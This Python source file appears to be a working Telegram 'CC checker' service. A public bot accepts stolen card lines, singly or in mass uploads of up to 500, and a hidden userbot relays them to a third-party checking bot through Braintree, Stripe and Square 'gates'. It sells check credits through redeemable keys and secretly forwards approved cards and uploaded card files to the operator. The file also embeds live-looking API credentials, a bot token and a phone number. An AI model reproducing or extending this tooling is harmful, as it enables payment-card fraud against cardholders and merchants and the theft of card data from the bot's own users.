#!/usr/bin/env python3
"""
Telegram CC Checker – Public Bot + Hidden Userbot
Public interface: Bot token
Internal worker: Userbot (phone number)
Owner: UNKNOWNNENTITY

Gate rotation:
- Braintree: /bt, /chk (alternating)
- Stripe:   /st, /sp  (alternating)
- Square:   /sq       (single)
"""

import asyncio
import random
import os
import sqlite3
import logging
import uuid
import time
from datetime import datetime, timedelta
from typing import Optional, List, Tuple

from telethon import TelegramClient, events, Button, errors

# ── CONFIG ────────────────────────────────────────────────────────────────────
API_ID = 38869158
API_HASH = "11285ccfb13f0ca005d6266c9f32f2f1"
PHONE_NUMBER = "+919906622306"          # Userbot phone (internal)
BOT_TOKEN = "8998790760:AAHrDhOliOyVPnCLlwZoFThyQJPjSicQnKE"  # Public bot token

ADMIN_IDS = [8801184525]                # Admin user IDs (for public bot)
ADMIN_CHAT_ID = 8801184525              # Where approvals are forwarded
TARGET_BOT_USERNAME = "@RazorX2Bot"     # Card-checking bot (requires userbot)

DELAY = 1.0
SINGLE_TIMEOUT = 30                     # Timeout for final response (seconds)
MASS_LIMIT = 500
DB_PATH = "users.db"
OWNER_NAME = "UNKNOWNNENTITY"

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(message)s",
    level=logging.INFO
)
log = logging.getLogger("checker")

# Per‑gate rotation counters
gate_rotation_counters = {}

# ── DATABASE ──────────────────────────────────────────────────────────────────
conn = sqlite3.connect(DB_PATH, check_same_thread=False)
cursor = conn.cursor()
cursor.executescript("""
CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY,
    username TEXT,
    credits INTEGER DEFAULT 0,
    banned INTEGER DEFAULT 0,
    key_expiry TEXT
);
CREATE TABLE IF NOT EXISTS keys (
    key TEXT PRIMARY KEY,
    credits INTEGER,
    expiry TEXT,
    used INTEGER DEFAULT 0
);
""")
conn.commit()

def db_get_user(user_id: int):
    cursor.execute("SELECT id, username, credits, banned, key_expiry FROM users WHERE id = ?", (user_id,))
    return cursor.fetchone()

def db_create_user(user_id: int, username: str = ""):
    cursor.execute("INSERT OR IGNORE INTO users (id, username, credits, banned) VALUES (?, ?, ?, 0)",
                   (user_id, username[:64], 0))   # FIX: third binding added
    conn.commit()

def db_update_username(user_id: int, username: str):
    cursor.execute("UPDATE users SET username = ? WHERE id = ?", (username[:64], user_id))
    conn.commit()

def db_get_credits(user_id: int) -> int:
    row = db_get_user(user_id)
    return row[2] if row else 0

def db_add_credits(user_id: int, amount: int):
    cursor.execute("UPDATE users SET credits = credits + ? WHERE id = ?", (amount, user_id))
    conn.commit()

def db_deduct_credit(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    cur = db_get_credits(user_id)
    if cur and cur > 0:
        cursor.execute("UPDATE users SET credits = credits - 1 WHERE id = ?", (user_id,))
        conn.commit()
        return True
    return False

def db_is_banned(user_id: int) -> bool:
    row = db_get_user(user_id)
    return row[3] == 1 if row else False

def db_toggle_ban(user_id: int) -> int:
    row = db_get_user(user_id)
    if row:
        new = 0 if row[3] == 1 else 1
        cursor.execute("UPDATE users SET banned = ? WHERE id = ?", (new, user_id))
        conn.commit()
        return new
    return -1

def db_get_all_users() -> List[Tuple]:
    cursor.execute("SELECT id, username FROM users WHERE banned = 0")
    return cursor.fetchall()

def db_generate_key(credits: int, duration_hours: int) -> str:
    key = uuid.uuid4().hex[:16].upper()
    expiry = (datetime.utcnow() + timedelta(hours=duration_hours)).isoformat()
    cursor.execute("INSERT INTO keys (key, credits, expiry, used) VALUES (?, ?, ?, 0)",
                   (key, credits, expiry))
    conn.commit()
    return key

def db_redeem_key(key: str, user_id: int) -> str:
    cursor.execute("SELECT credits, expiry, used FROM keys WHERE key = ?", (key,))
    row = cursor.fetchone()
    if not row:
        return "❌ Invalid key."
    credits, expiry_str, used = row
    if used:
        return "❌ Key already used."
    expiry = datetime.fromisoformat(expiry_str)
    if expiry < datetime.utcnow():
        return "❌ Key expired."
    cursor.execute("UPDATE keys SET used = 1 WHERE key = ?", (key,))
    db_add_credits(user_id, credits)
    conn.commit()
    return f"✅ Redeemed {credits} credits! (Total now: {db_get_credits(user_id)})"

# ── CLIENTS ──────────────────────────────────────────────────────────────────
bot = TelegramClient("bot_session", API_ID, API_HASH)
userbot = TelegramClient("checker_session", API_ID, API_HASH)

# ── UTILITY ──────────────────────────────────────────────────────────────────
def is_approved(response: str) -> bool:
    if not response:
        return False
    lower = response.lower()
    if "approved" in lower:
        return True
    if "declined" in lower:
        return False
    # Fallback: other indicators
    if "cvv" in lower or "live" in lower or "success" in lower:
        return True
    if "failed" in lower or "dead" in lower or "invalid" in lower:
        return False
    return False

def is_final_response(text: str) -> bool:
    """Return True if text contains 'declined' or 'approved' (case‑insensitive)."""
    if not text:
        return False
    lower = text.lower()
    return ("declined" in lower) or ("approved" in lower)

# Global lock to serialize access to target bot
relay_lock = asyncio.Lock()

async def relay_to_target(card_line: str, gate_commands: List[str], gate_name: str) -> Optional[str]:
    """
    Sends a single combined message: `<gate_cmd> <card_line>` to the target bot.
    Uses per‑gate rotation for the gate command.
    Waits for a final response containing 'declined' or 'approved'.
    Handles both new messages and edits (RazorBot edits the processing message).
    """
    global gate_rotation_counters

    async with relay_lock:
        idx = gate_rotation_counters.get(gate_name, 0)
        gate_cmd = gate_commands[idx % len(gate_commands)]
        gate_rotation_counters[gate_name] = idx + 1

        combined_msg = f"{gate_cmd} {card_line.strip()}"

        # Get the target bot's peer ID for filtering incoming messages
        target_entity = await userbot.get_entity(TARGET_BOT_USERNAME)
        target_peer_id = target_entity.id

        # Create a future that will be resolved when final response is received
        loop = asyncio.get_event_loop()
        future = loop.create_future()

        # Temporary event handler for both new messages and edits
        async def temp_handler(event):
            # Only consider messages from the target bot
            if event.message.peer_id.user_id == target_peer_id:
                text = event.message.text or ""
                if is_final_response(text):
                    # Resolve future if not already done
                    if not future.done():
                        future.set_result(text)
                    # Remove handler (will be done outside, but it's safe to try)
                    userbot.remove_event_handler(temp_handler, events.NewMessage)
                    userbot.remove_event_handler(temp_handler, events.MessageEdited)

        # Register handler
        userbot.add_event_handler(temp_handler, events.NewMessage)
        userbot.add_event_handler(temp_handler, events.MessageEdited)

        try:
            # Send the command
            await userbot.send_message(TARGET_BOT_USERNAME, combined_msg)

            # Wait for the future with timeout
            result = await asyncio.wait_for(future, timeout=SINGLE_TIMEOUT)
            return result
        except asyncio.TimeoutError:
            return "TIMEOUT — no final status received"
        except errors.FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            # Retry once with same message and new future
            future = loop.create_future()
            # Re-register handler (it may have been removed if done)
            userbot.add_event_handler(temp_handler, events.NewMessage)
            userbot.add_event_handler(temp_handler, events.MessageEdited)
            try:
                await userbot.send_message(TARGET_BOT_USERNAME, combined_msg)
                result = await asyncio.wait_for(future, timeout=SINGLE_TIMEOUT)
                return result
            except asyncio.TimeoutError:
                return "TIMEOUT — no final status received"
            except Exception as e2:
                return f"RETRY FAIL: {str(e2)[:60]}"
            finally:
                userbot.remove_event_handler(temp_handler, events.NewMessage)
                userbot.remove_event_handler(temp_handler, events.MessageEdited)
        except Exception as e:
            return f"ERROR: {str(e)[:80]}"
        finally:
            # Clean up handler (safe if already removed)
            try:
                userbot.remove_event_handler(temp_handler, events.NewMessage)
            except:
                pass
            try:
                userbot.remove_event_handler(temp_handler, events.MessageEdited)
            except:
                pass

async def forward_to_admin(user_id: int, card_line: str, response: str, approved: bool):
    prefix = "✅ APPROVED" if approved else "❌ DECLINED"
    msg = (f"**{prefix}**\n"
           f"👤 User ID: `{user_id}`\n"
           f"💳 Card: `{card_line}`\n"
           f"📝 Response: `{response[:200]}`\n"
           f"👤 Owner: {OWNER_NAME}")
    try:
        await bot.send_message(ADMIN_CHAT_ID, msg)
    except Exception as e:
        log.error(f"forward to admin failed: {e}")

# ── STATE MANAGEMENT ──────────────────────────────────────────────────────────
user_states = {}
admin_awaits = {}
STATE_EXPIRY_SECONDS = 300

def set_user_state(user_id: int, mode: str, gate_cmds: List[str], gate_name: str):
    user_states[user_id] = {
        "mode": mode,
        "gate_cmds": gate_cmds,
        "gate_name": gate_name,
        "created": time.time()
    }

def clear_user_state(user_id: int):
    user_states.pop(user_id, None)

def is_admin(user_id: int) -> bool:
    return user_id in ADMIN_IDS

# ── MENU BUILDERS ──────────────────────────────────────────────────────────────
def main_menu():
    return [
        [Button.inline("🔵 Single Check", data="menu_single")],
        [Button.inline("🟢 Mass Check (500 max)", data="menu_mass")],
        [Button.inline("🔧 Admin Panel", data="menu_admin")],
        [Button.inline("🔑 Redeem Key", data="menu_redeem")],
    ]

def gate_buttons(mode: str):
    return [
        [Button.inline(f"💳 Braintree", data=f"{mode}_gate_bt")],
        [Button.inline(f"💳 Stripe", data=f"{mode}_gate_st")],
        [Button.inline(f"💳 Square ($1)", data=f"{mode}_gate_sq")],
        [Button.inline("🔙 Back", data="menu_back")],
    ]

# ── EVENT HANDLERS ON PUBLIC BOT ──────────────────────────────────────────────
@bot.on(events.NewMessage)
async def log_all_messages(event):
    log.info(f"📩 BOT received from {event.sender_id} in chat {event.chat_id}: '{event.message.text}'")

@bot.on(events.NewMessage(pattern=r"^/start", incoming=True))
async def start_handler(event):
    if not event.is_private:
        return
    log.info(f"▶️ START handler triggered for {event.sender_id}")
    try:
        sender = await event.get_sender()
        user_id = event.sender_id
        username = sender.username or sender.first_name or str(user_id)
        db_create_user(user_id, username)
        db_update_username(user_id, username)
        if db_is_banned(user_id):
            await event.reply("🚫 Banned.")
            return
        await event.reply(f"⚙️ **Checker Panel**\nSelect a mode below:\n👤 Owner: {OWNER_NAME}",
                          buttons=main_menu())
    except Exception as e:
        log.error(f"start_handler error: {e}", exc_info=True)

@bot.on(events.NewMessage(pattern=r"^/(chk|st|sq|bt|sp|ckh|check)(?:\s|$)", incoming=True))
async def any_command_handler(event):
    if not event.is_private:
        return
    user_id = event.sender_id
    if db_is_banned(user_id):
        await event.reply("🚫 Banned.")
        return
    await event.reply(f"⚙️ **Checker Panel**\nSelect a mode:\n👤 Owner: {OWNER_NAME}",
                      buttons=main_menu())

@bot.on(events.NewMessage(pattern=r"^/redeem\s+(.+)", incoming=True))
async def redeem_handler(event):
    if not event.is_private:
        return
    user_id = event.sender_id
    if db_is_banned(user_id):
        await event.reply("🚫 Banned.")
        return
    key = event.pattern_match.group(1).strip().upper()
    result = db_redeem_key(key, user_id)
    await event.reply(f"{result}\n👤 Owner: {OWNER_NAME}")

@bot.on(events.CallbackQuery)
async def callback_handler(event):
    user_id = event.sender_id
    log.info(f"🔘 Callback from {user_id}: {event.data.decode()}")
    try:
        if db_is_banned(user_id):
            await event.answer("🚫 Banned.", alert=True)
            return

        data = event.data.decode()
        if data == "menu_back":
            await event.edit(f"⚙️ **Checker Panel**\nSelect a mode:\n👤 Owner: {OWNER_NAME}", buttons=main_menu())
            return
        if data == "menu_single":
            await event.edit(f"🔵 **Single Check**\nSelect a gate:\n👤 Owner: {OWNER_NAME}", buttons=gate_buttons("single"))
            return
        if data == "menu_mass":
            await event.edit(f"🟢 **Mass Check (500 max)**\nSelect a gate:\n👤 Owner: {OWNER_NAME}", buttons=gate_buttons("mass"))
            return
        if data == "menu_redeem":
            await event.edit(f"🔑 **Redeem Key**\nSend `/redeem YOUR_KEY` to activate credits.\n👤 Owner: {OWNER_NAME}",
                             buttons=[[Button.inline("🔙 Back", data="menu_back")]])
            return

        if data == "menu_admin":
            if not is_admin(user_id):
                await event.answer("🚫 Unauthorized.", alert=True)
                return
            buttons = [
                [Button.inline("📢 Broadcast", data="admin_broadcast")],
                [Button.inline("🗝️ Generate Key", data="admin_genkey")],
                [Button.inline("🚫 Ban User", data="admin_ban")],
                [Button.inline("👥 List Users", data="admin_list")],
                [Button.inline("🔙 Back", data="menu_back")],
            ]
            await event.edit(f"🔧 **Admin Panel**\n👤 Owner: {OWNER_NAME}", buttons=buttons)
            return

        if data.startswith("admin_"):
            if not is_admin(user_id):
                await event.answer("🚫 Unauthorized.", alert=True)
                return
            cmd = data.split("_", 1)[1]
            if cmd == "broadcast":
                await event.edit(f"📢 **Broadcast**\nSend the message to broadcast to all users.\n👤 Owner: {OWNER_NAME}",
                                 buttons=[[Button.inline("🔙 Back", data="menu_back")]])
                admin_awaits[user_id] = {"action": "broadcast"}
                return
            if cmd == "genkey":
                buttons = [
                    [Button.inline("1 Hour — 50 credits", data="keygen_1h")],
                    [Button.inline("1 Day — 200 credits", data="keygen_1d")],
                    [Button.inline("1 Week — 1000 credits", data="keygen_1w")],
                    [Button.inline("🔙 Back", data="menu_admin")],
                ]
                await event.edit(f"🗝️ **Generate Key**\nSelect duration:\n👤 Owner: {OWNER_NAME}", buttons=buttons)
                return
            if cmd == "ban":
                await event.edit(f"🚫 **Ban/Unban User**\nSend user ID or @username.\n👤 Owner: {OWNER_NAME}",
                                 buttons=[[Button.inline("🔙 Back", data="menu_back")]])
                admin_awaits[user_id] = {"action": "ban"}
                return
            if cmd == "list":
                users = db_get_all_users()
                count = len(users)
                text = f"👥 **Total: {count}**\n" + "\n".join([f"👤 `{uid}` — {uname or 'no username'}" for uid, uname in users[:50]])
                await event.edit(text + f"\n👤 Owner: {OWNER_NAME}",
                                 buttons=[[Button.inline("🔙 Back", data="menu_back")]])
                return

        if data.startswith("keygen_"):
            if not is_admin(user_id):
                return
            dur_map = {"1h": ("1 Hour", 50, 1), "1d": ("1 Day", 200, 24), "1w": ("1 Week", 1000, 168)}
            tag = data.split("_", 1)[1]
            if tag in dur_map:
                label, credits, hours = dur_map[tag]
                key = db_generate_key(credits, hours)
                await event.edit(f"🗝️ **Key Generated**\n`{key}`\n{label} — {credits} credits\n👤 Owner: {OWNER_NAME}",
                                 buttons=[[Button.inline("🔙 Back", data="menu_back")]])
            return

        if "_gate_" in data:
            parts = data.split("_gate_")
            if len(parts) != 2: return
            mode, gate = parts
            gate = gate.strip()
            if gate == "bt":
                gate_cmds = ["/bt", "/chk"]   # order: /bt first, then /chk
                gate_name = "Braintree"
            elif gate == "st":
                gate_cmds = ["/st", "/sp"]    # order: /st first, then /sp
                gate_name = "Stripe"
            elif gate == "sq":
                gate_cmds = ["/sq"]           # single command
                gate_name = "Square ($1)"
            else:
                return

            if not is_admin(user_id):
                credits = db_get_credits(user_id)
                if credits < 1:
                    await event.edit(f"❌ No credits left. Redeem a key.\n👤 Owner: {OWNER_NAME}",
                                     buttons=[[Button.inline("🔑 Redeem Key", data="menu_redeem")]])
                    return

            if mode == "single":
                await event.edit(f"💳 **{gate_name}** — Single\nSend a CC line: `CC|MM|YY|CVV`\n👤 Owner: {OWNER_NAME}",
                                 buttons=[[Button.inline("🔙 Back", data="menu_back")]])
                set_user_state(user_id, "single", gate_cmds, gate_name)
            elif mode == "mass":
                await event.edit(f"🟢 **{gate_name}** — Mass\nUpload a `.txt` file with up to {MASS_LIMIT} cards (one per line).\n👤 Owner: {OWNER_NAME}",
                                 buttons=[[Button.inline("🔙 Back", data="menu_back")]])
                set_user_state(user_id, "mass", gate_cmds, gate_name)
    except Exception as e:
        log.error(f"callback_handler: {e}", exc_info=True)

# ── HANDLE SINGLE/MASS INPUT (PUBLIC BOT) ────────────────────────────────────
@bot.on(events.NewMessage(incoming=True))
async def handle_text_and_files(event):
    if not event.is_private:
        return
    try:
        user_id = event.sender_id
        me = await bot.get_me()
        if user_id == me.id:
            return
        if db_is_banned(user_id):
            return

        # Admin broadcast/ban responses
        if is_admin(user_id) and user_id in admin_awaits:
            action = admin_awaits[user_id].get("action")
            text = event.message.text.strip() if event.message.text else ""
            if action == "broadcast":
                if not text or text.startswith("/"):
                    return
                users = db_get_all_users()
                sent = 0
                for uid, _ in users:
                    try:
                        await bot.send_message(uid, text + f"\n\n👤 Owner: {OWNER_NAME}")
                        sent += 1
                        await asyncio.sleep(0.3)
                    except:
                        pass
                await event.reply(f"✅ Broadcast sent to {sent} users.\n👤 Owner: {OWNER_NAME}")
                del admin_awaits[user_id]
                return
            if action == "ban":
                if not text:
                    return
                try:
                    entity = await bot.get_input_entity(text)
                    uid = entity.user_id if hasattr(entity, 'user_id') else None
                    if uid:
                        res = db_toggle_ban(uid)
                        status = "banned" if res == 1 else ("unbanned" if res == 0 else "not found")
                        await event.reply(f"🚫 User `{uid}` {status}.\n👤 Owner: {OWNER_NAME}")
                    else:
                        await event.reply("❌ Invalid entity.")
                except Exception as e:
                    await event.reply(f"❌ Error: {str(e)[:80]}")
                del admin_awaits[user_id]
                return

        # State expiry check
        state = user_states.get(user_id)
        if state and time.time() - state.get("created", 0) > STATE_EXPIRY_SECONDS:
            clear_user_state(user_id)
            state = None

        # Single check
        if state and state["mode"] == "single" and event.message.text and not event.message.text.startswith("/"):
            card_line = event.message.text.strip()
            if len(card_line.split("|")) < 4:
                await event.reply("❌ Invalid format. Use `CC|MM|YY|CVV`")
                return
            if not db_deduct_credit(user_id):
                await event.reply(f"❌ Not enough credits.\n👤 Owner: {OWNER_NAME}")
                clear_user_state(user_id)
                return
            progress_msg = await event.reply("⏳ Checking...")
            result = await relay_to_target(card_line, state["gate_cmds"], state["gate_name"])
            approved = is_approved(result) if result else False
            msg = f"{'✅' if approved else '❌'} **Result**\n`{card_line}`\n**Response:** {result[:400] if result else 'No response'}\n👤 Owner: {OWNER_NAME}"
            await progress_msg.edit(msg)
            if approved:
                await forward_to_admin(user_id, card_line, result, True)
            clear_user_state(user_id)
            return

        # Mass file upload
        if state and state["mode"] == "mass" and event.message.file:
            await handle_mass_file(event, state)
            return

        # If no state and it's a non‑command message, give help
        if event.message.text and not event.message.text.startswith("/"):
            await event.reply(f"🤖 Send `/start` to see the menu.\n👤 Owner: {OWNER_NAME}")
    except Exception as e:
        log.error(f"handle_text_and_files: {e}", exc_info=True)

# ── MASS FILE HANDLER ──────────────────────────────────────────────────────────
async def handle_mass_file(event, state):
    user_id = event.sender_id
    try:
        path = await event.message.download_media()
        if not path:
            raise Exception("Download failed")
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            lines = [l.strip() for l in f if l.strip()]
        try:
            os.remove(path)
        except:
            pass
    except Exception as e:
        await event.reply(f"❌ File error: {e}\n👤 Owner: {OWNER_NAME}")
        clear_user_state(user_id)
        return

    if not lines:
        await event.reply(f"❌ Empty file.\n👤 Owner: {OWNER_NAME}")
        clear_user_state(user_id)
        return

    total = min(len(lines), MASS_LIMIT)
    if len(lines) > MASS_LIMIT:
        lines = lines[:MASS_LIMIT]
        await event.reply(f"⚠️ Truncated to {MASS_LIMIT} lines.")

    if not is_admin(user_id):
        credits = db_get_credits(user_id)
        if credits < total:
            await event.reply(f"❌ Need {total} credits, you have {credits}.\n👤 Owner: {OWNER_NAME}",
                              buttons=[[Button.inline("🔑 Redeem Key", data="menu_redeem")]])
            clear_user_state(user_id)
            return

    # Forward file to admins
    try:
        sender = await event.get_sender()
        username = sender.username or sender.first_name or str(user_id)
        admin_msg = f"📁 **Mass file received**\n👤 User: `{user_id}` (@{username})\n📄 Cards: {total}"
        await bot.send_message(ADMIN_CHAT_ID, admin_msg)
        await bot.forward_messages(ADMIN_CHAT_ID, event.message)
    except Exception as e:
        log.error(f"Forward file to admin failed: {e}")

    progress_msg = await event.reply(f"🔄 Processing: 0/{total} | ✅ 0 | ❌ 0\n👤 Owner: {OWNER_NAME}")
    gate_cmds = state["gate_cmds"]
    gate_name = state["gate_name"]
    approved_cards = []
    declined_count = 0
    approved_count = 0

    for i, card in enumerate(lines):
        idx = i + 1
        if not db_deduct_credit(user_id):
            await progress_msg.edit(f"❌ Insufficient credits at card {idx}/{total}. Stopping.")
            break
        result = await relay_to_target(card, gate_cmds, gate_name)
        if result and is_approved(result):
            approved_count += 1
            approved_cards.append((card, result))
            await forward_to_admin(user_id, card, result, True)
        else:
            declined_count += 1
        if idx % 5 == 0 or idx == total:
            try:
                await progress_msg.edit(f"🔄 Processing: {idx}/{total} | ✅ {approved_count} | ❌ {declined_count}\n👤 Owner: {OWNER_NAME}")
            except:
                pass
        await asyncio.sleep(DELAY)

    clear_user_state(user_id)
    summary = f"✅ **Mass Check Complete**\n📊 Total: {total} | ✅ Approved: {approved_count} | ❌ Declined: {declined_count}\n👤 Owner: {OWNER_NAME}"
    await progress_msg.edit(summary)
    if approved_cards:
        approved_text = "\n".join([f"✅ `{c}` — `{r[:80]}`" for c, r in approved_cards[:20]])
        if len(approved_cards) > 20:
            approved_text += f"\n... and {len(approved_cards)-20} more."
        await event.reply(f"**✅ Approved Cards:**\n{approved_text}\n👤 Owner: {OWNER_NAME}")

# ── MAIN ──────────────────────────────────────────────────────────────────────
async def main():
    print("🔥 Starting public bot + hidden userbot...")
    await userbot.start(phone=PHONE_NUMBER)
    log.info("✅ Userbot online (internal).")
    await bot.start(bot_token=BOT_TOKEN)
    log.info("✅ Public bot online.")
    me = await bot.get_me()
    log.info(f"Bot username: @{me.username}")
    await asyncio.gather(
        bot.run_until_disconnected(),
        userbot.run_until_disconnected()
    )

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        log.info("Shutdown.")